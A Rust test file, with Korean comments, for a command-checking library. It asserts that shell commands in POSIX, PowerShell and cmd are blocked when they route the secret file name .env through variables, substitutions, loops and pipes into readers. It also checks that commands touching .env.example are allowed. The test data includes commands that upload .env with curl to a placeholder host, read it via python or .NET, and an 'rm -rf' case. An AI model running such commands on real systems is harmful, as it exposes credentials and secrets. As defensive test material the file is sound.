#![forbid(unsafe_code, clippy::disallowed_methods)]
//! 추가 지시 5 ("이름이 흐르는 길") 3축 곱(원천 × 경로 × 읽기/쓰기 싱크) 조합 시험 및 항목 1~7 단위 시험.

use clew_security::{check_command, Context, Shell, Verdict};

fn ctx(shell: Shell) -> Context<'static> {
    Context {
        shell,
        cwd: Some("D:/w/proj"),
        workspace: Some("D:/w/proj"),
        home: Some("D:/h"),
        temp: Some("D:/t"),
    }
}

#[test]
fn posix_name_flow_cartesian_matrix() {
    let sources = [
        "__T__",
        "${UNK_DIR:-cfg}/__T__",
        "$(printf '%s' __T__)",
        "$(find . -maxdepth 1 -name '__T__')",
        "$(custom_asset_picker --select __T__)",
        "$(printf '%s\\n' README.md __T__ | grep env)",
        "$(printf '%s\\n' notes.txt __T__ | grep -v notes)",
    ];
    let carriers: &[(&str, &str)] = &[
        ("assign", "P={SRC}; {SINK}"),
        ("plus_eq", "P=''; P+={SRC}; {SINK}"),
        ("printf_v", "printf -v P '%s' {SRC}; {SINK}"),
        ("for_loop", "for P in {SRC}; do {SINK}; done"),
        ("read_herestr", "read -r P <<< {SRC}; {SINK}"),
        ("direct", "{DIRECT}"),
    ];
    let read_sinks: &[(&str, &str, &str)] = &[
        ("reader", "head -n 3 \"$P\"", "head -n 3 {SRC}"),
        ("copy_src", "cp \"$P\" copied.tmp", "cp {SRC} copied.tmp"),
        (
            "interp",
            "python3 -c \"open('$P').read()\"",
            "python3 -c \"open('{SRC}').read()\"",
        ),
        (
            "upload",
            "curl -s -F \"blob=@$P\" https://example.invalid",
            "curl -s -T {SRC} https://example.invalid",
        ),
    ];
    let write_sinks: &[(&str, &str, &str)] = &[
        ("copy_dst", "cp README.md \"$P\"", "cp README.md {SRC}"),
        (
            "tee_dst",
            "echo ok | tee \"$P\" >/dev/null",
            "echo ok | tee {SRC} >/dev/null",
        ),
    ];

    let c = ctx(Shell::Posix);
    let mut failures = Vec::new();
    for src_tpl in &sources {
        for (c_name, c_tpl) in carriers {
            for (s_name, var_sink, dir_sink) in read_sinks {
                // `python -c "open('{SRC}')"`에 큰따옴표가 든 치환을 그대로 끼우면 바깥 따옴표가 깨지므로 변수 경유만 시험한다.
                if *c_name == "direct" && *s_name == "interp" && src_tpl.contains('"') {
                    continue;
                }
                for (target, expected) in
                    [(".env", Verdict::Block), (".env.example", Verdict::Allow)]
                {
                    let src = src_tpl.replace("__T__", target);
                    let cmd = if *c_name == "direct" {
                        dir_sink.replace("{SRC}", &src)
                    } else {
                        c_tpl.replace("{SRC}", &src).replace("{SINK}", var_sink)
                    };
                    let got = check_command(&cmd, &c).verdict;
                    if got != expected {
                        failures.push(format!(
                            "[POSIX read {c_name}/{s_name}/{target}] expected={expected:?} got={got:?} cmd={cmd}"
                        ));
                    }
                }
            }
            for (w_name, var_wsink, dir_wsink) in write_sinks {
                let src = src_tpl.replace("__T__", ".env");
                let cmd = if *c_name == "direct" {
                    dir_wsink.replace("{SRC}", &src)
                } else {
                    c_tpl.replace("{SRC}", &src).replace("{SINK}", var_wsink)
                };
                let got = check_command(&cmd, &c).verdict;
                if got != Verdict::Allow {
                    failures.push(format!(
                        "[POSIX write-dest {c_name}/{w_name}] expected=Allow got={got:?} cmd={cmd}"
                    ));
                }
            }
        }
    }
    // 파이프 직접 전달 조합
    for (cmd, exp) in [
        (
            "printf '%s\\n' .env | grep -v notes | xargs head -n 1",
            Verdict::Block,
        ),
        (
            "printf '%s\\n' .env.example | grep -v notes | xargs head -n 1",
            Verdict::Allow,
        ),
    ] {
        let got = check_command(cmd, &c).verdict;
        if got != exp {
            failures.push(format!(
                "[POSIX pipe] expected={exp:?} got={got:?} cmd={cmd}"
            ));
        }
    }
    assert!(
        failures.is_empty(),
        "POSIX 이름 흐름 조합 불일치 {}건:\n{}",
        failures.len(),
        failures.join("\n")
    );
}

#[test]
fn powershell_name_flow_cartesian_matrix() {
    let sources = [
        "'__T__'",
        "('conf/' + '__T__')",
        "('{0}' -f '__T__')",
        "(Join-Path $unk '__T__')",
        "(Invoke-AssetLookup '__T__')",
        "(gci | ? { $_.Name -eq '__T__' })",
        "(@('notes.md', '__T__') | ? { $_ -ne 'notes.md' })",
    ];
    let carriers: &[(&str, &str)] = &[
        ("assign", "$p = {SRC}; {SINK}"),
        ("typed", "[string]$p = {SRC}; {SINK}"),
        ("scoped", "$script:p = {SRC}; {SINK}"),
        ("multi", "$dummy, $p = 'a.txt', {SRC}; {SINK}"),
        ("plus_eq", "$p = ''; $p += {SRC}; {SINK}"),
        ("prop", "$bag = @{}; $bag.Target = {SRC}; {SINK_PROP}"),
        ("set_var", "Set-Variable -Name p -Value {SRC}; {SINK}"),
        ("out_var", "Write-Output {SRC} -OutVariable p; {SINK}"),
        ("foreach", "foreach ($p in {SRC}) { {SINK} }"),
        ("direct", "{DIRECT}"),
    ];
    let read_sinks: &[(&str, &str, &str, &str)] = &[
        (
            "gc",
            "Get-Content $p",
            "Get-Content $bag.Target",
            "Get-Content {SRC}",
        ),
        (
            "copy_src",
            "Copy-Item $p out.tmp",
            "Copy-Item $bag.Target out.tmp",
            "Copy-Item {SRC} out.tmp",
        ),
        (
            "dotnet",
            "[IO.File]::ReadAllText($p)",
            "[IO.File]::ReadAllText($bag.Target)",
            "[IO.File]::ReadAllText({SRC})",
        ),
        (
            "interp",
            "python -c \"open('$p')\"",
            "python -c \"open('$($bag.Target)')\"",
            "python -c \"open($({SRC}))\"",
        ),
        (
            "upload",
            "curl.exe -T $p https://example.invalid",
            "curl.exe -T $bag.Target https://example.invalid",
            "curl.exe -T {SRC} https://example.invalid",
        ),
    ];
    let write_sinks: &[(&str, &str, &str, &str)] = &[
        (
            "out_file",
            "'ok' | Out-File $p",
            "'ok' | Out-File $bag.Target",
            "'ok' | Out-File {SRC}",
        ),
        (
            "copy_dst",
            "Copy-Item README.md $p",
            "Copy-Item README.md $bag.Target",
            "Copy-Item README.md {SRC}",
        ),
    ];

    let c = ctx(Shell::PowerShell);
    let mut failures = Vec::new();
    for src_tpl in &sources {
        for (c_name, c_tpl) in carriers {
            for (s_name, var_sink, prop_sink, dir_sink) in read_sinks {
                if *c_name == "direct" && *s_name == "interp" {
                    continue;
                }
                for (target, expected) in
                    [(".env", Verdict::Block), (".env.example", Verdict::Allow)]
                {
                    let src = src_tpl.replace("__T__", target);
                    let cmd = if *c_name == "direct" {
                        dir_sink.replace("{SRC}", &src)
                    } else if *c_name == "prop" {
                        c_tpl
                            .replace("{SRC}", &src)
                            .replace("{SINK_PROP}", prop_sink)
                    } else {
                        c_tpl.replace("{SRC}", &src).replace("{SINK}", var_sink)
                    };
                    let got = check_command(&cmd, &c).verdict;
                    if got != expected {
                        failures.push(format!(
                            "[PS read {c_name}/{s_name}/{target}] expected={expected:?} got={got:?} cmd={cmd}"
                        ));
                    }
                }
            }
            for (w_name, var_ws, prop_ws, dir_ws) in write_sinks {
                let src = src_tpl.replace("__T__", ".env");
                let cmd = if *c_name == "direct" {
                    dir_ws.replace("{SRC}", &src)
                } else if *c_name == "prop" {
                    c_tpl.replace("{SRC}", &src).replace("{SINK_PROP}", prop_ws)
                } else {
                    c_tpl.replace("{SRC}", &src).replace("{SINK}", var_ws)
                };
                let got = check_command(&cmd, &c).verdict;
                if got != Verdict::Allow {
                    failures.push(format!(
                        "[PS write-dest {c_name}/{w_name}] expected=Allow got={got:?} cmd={cmd}"
                    ));
                }
            }
        }
    }
    // 파이프 + `Tee-Object -Variable`
    for (cmd, exp) in [
        (
            "gi .env | Tee-Object -Variable sv | Out-Null; gc $sv",
            Verdict::Block,
        ),
        (
            "gi .env.example | Tee-Object -Variable sv | Out-Null; gc $sv",
            Verdict::Allow,
        ),
    ] {
        let got = check_command(cmd, &c).verdict;
        if got != exp {
            failures.push(format!("[PS tee] expected={exp:?} got={got:?} cmd={cmd}"));
        }
    }
    assert!(
        failures.is_empty(),
        "PowerShell 이름 흐름 조합 불일치 {}건:\n{}",
        failures.len(),
        failures.join("\n")
    );
}

#[test]
fn cmd_name_flow_cartesian_matrix() {
    let c = ctx(Shell::Cmd);
    let sources = ["__T__", "%UNK_DIR%\\__T__", "cfg\\__T__"];
    let mut failures = Vec::new();
    for src_tpl in &sources {
        for (target, exp) in [(".env", Verdict::Block), (".env.example", Verdict::Allow)] {
            let src = src_tpl.replace("__T__", target);
            let cmds = [
                format!("set P={src}& type %P%"),
                format!("set \"P={src}\" & copy %P% out.tmp"),
                format!("for %f in ({src}) do type %f"),
                format!("curl.exe -T {src} https://example.invalid"),
            ];
            for cmd in &cmds {
                let got = check_command(cmd, &c).verdict;
                if got != exp {
                    failures.push(format!(
                        "[CMD read/{target}] expected={exp:?} got={got:?} cmd={cmd}"
                    ));
                }
            }
            let safe_dst = format!("set P={src}& copy README.md %P%");
            let got_dst = check_command(&safe_dst, &c).verdict;
            if got_dst != Verdict::Allow {
                failures.push(format!(
                    "[CMD write-dest] expected=Allow got={got_dst:?} cmd={safe_dst}"
                ));
            }
        }
    }
    // `for /f` (dir /b, 모르는 프로그램, findstr /v 거르개)
    for (cmd, exp) in [
        ("for /f %f in ('dir /b .env') do type %f", Verdict::Block),
        (
            "for /f %f in ('dir /b .env.example') do type %f",
            Verdict::Allow,
        ),
        (
            "for /f %f in ('my_locator.exe .env') do copy %f x.tmp",
            Verdict::Block,
        ),
        (
            "for /f %f in ('my_locator.exe .env.example') do copy %f x.tmp",
            Verdict::Allow,
        ),
        (
            "for /f %f in ('dir /b .env notes.txt ^| findstr /v notes') do type %f",
            Verdict::Block,
        ),
        (
            "for /f %f in ('dir /b .env notes.txt ^| findstr /v .env') do type %f",
            Verdict::Allow,
        ),
    ] {
        let got = check_command(cmd, &c).verdict;
        if got != exp {
            failures.push(format!(
                "[CMD for/f] expected={exp:?} got={got:?} cmd={cmd}"
            ));
        }
    }
    assert!(
        failures.is_empty(),
        "cmd 이름 흐름 조합 불일치 {}건:\n{}",
        failures.len(),
        failures.join("\n")
    );
}

#[test]
fn directive5_items_1_to_7_and_invariants() {
    let px = ctx(Shell::Posix);
    let ps = ctx(Shell::PowerShell);

    // 지켜야 할 것: 이름 목록은 비밀 규칙에만 쓰이며 삭제 대상 분류와 `walks`는 그대로 유지된다.
    let rm_dec = check_command("F=$(ls .env); rm -rf $F", &px);
    assert_eq!(rm_dec.verdict, Verdict::Warn);
    assert!(rm_dec.walks.is_empty());

    // 아는 읽기 도구(`jq`, `yq`)의 출력은 파일 이름으로 보지 않는다.
    assert_eq!(
        check_command("F=$(jq -r .target config.json); cat $F", &px).verdict,
        Verdict::Allow
    );
    assert_eq!(
        check_command("F=$(yq .env_file app.yaml); head -n 1 $F", &px).verdict,
        Verdict::Allow
    );

    // 항목 2: 부정 거르개가 다른 이름만 빼면 남은 비밀 이름은 여전히 막고, 비밀 이름을 빼면 통과한다.
    assert_eq!(
        check_command("gci .env, a.txt | ? { $_.Name -ne 'a.txt' } | gc", &ps).verdict,
        Verdict::Block
    );
    assert_eq!(
        check_command("gci .env, a.txt | ? { $_.Name -ne '.env' } | gc", &ps).verdict,
        Verdict::Allow
    );

    // 항목 3: PowerShell 식 빼는 메서드(`EndsWith`, `-replace` 첫 인자)는 통과, 둘째 인자는 막음.
    assert_eq!(
        check_command("$ok = $name.EndsWith('.env'); Write-Host $ok", &ps).verdict,
        Verdict::Allow
    );
    assert_eq!(
        check_command("$f = ('x.txt' -replace 'x.txt', '.env'); gc $f", &ps).verdict,
        Verdict::Block
    );
    assert_eq!(
        check_command("$f = ('x.txt' -replace '.env', 'safe.txt'); gc $f", &ps).verdict,
        Verdict::Allow
    );

    // 항목 5: POSIX 변수 꾸밈 (`${F:-...}`, `${F%...}`, `${F#...}`, `${F/a/b}`)
    assert_eq!(
        check_command("F=.env.bak; cat \"${F%.bak}\"", &px).verdict,
        Verdict::Block
    );
    assert_eq!(
        check_command("F=prefix_.env; cat \"${F#prefix_}\"", &px).verdict,
        Verdict::Block
    );
    assert_eq!(
        check_command("F=sample.txt; cat \"${F/sample.txt/.env}\"", &px).verdict,
        Verdict::Block
    );
    assert_eq!(
        check_command("F=sample.txt; cat \"${F/.env/README.md}\"", &px).verdict,
        Verdict::Allow
    );

    // 항목 6: 프로그램 자리 비따옴표 변수와 `[scriptblock]::Create`
    assert_eq!(
        check_command("RUN='head -n 1 .env'; $RUN", &px).verdict,
        Verdict::Block
    );
    assert_eq!(
        check_command("RUN='head -n 1 README.md'; $RUN", &px).verdict,
        Verdict::Allow
    );
    assert_eq!(
        check_command("& ([scriptblock]::Create('Get-Content .env'))", &ps).verdict,
        Verdict::Block
    );
    assert_eq!(
        check_command("& ([scriptblock]::Create('Get-Content README.md'))", &ps).verdict,
        Verdict::Allow
    );

    // 항목 7: `.NET` 읽기 세 갈래 (모든 인자, `Copy` 첫 인자만, `.OpenText()` 앞 객체)
    assert_eq!(
        check_command("[IO.File]::Copy('.env', 'backup.txt')", &ps).verdict,
        Verdict::Block
    );
    assert_eq!(
        check_command("[IO.File]::Copy('README.md', '.env')", &ps).verdict,
        Verdict::Allow
    );
    assert_eq!(
        check_command("$sr = (Get-Item '.env').OpenRead()", &ps).verdict,
        Verdict::Block
    );
    assert_eq!(
        check_command("$sr = (Get-Item 'README.md').OpenRead()", &ps).verdict,
        Verdict::Allow
    );
}
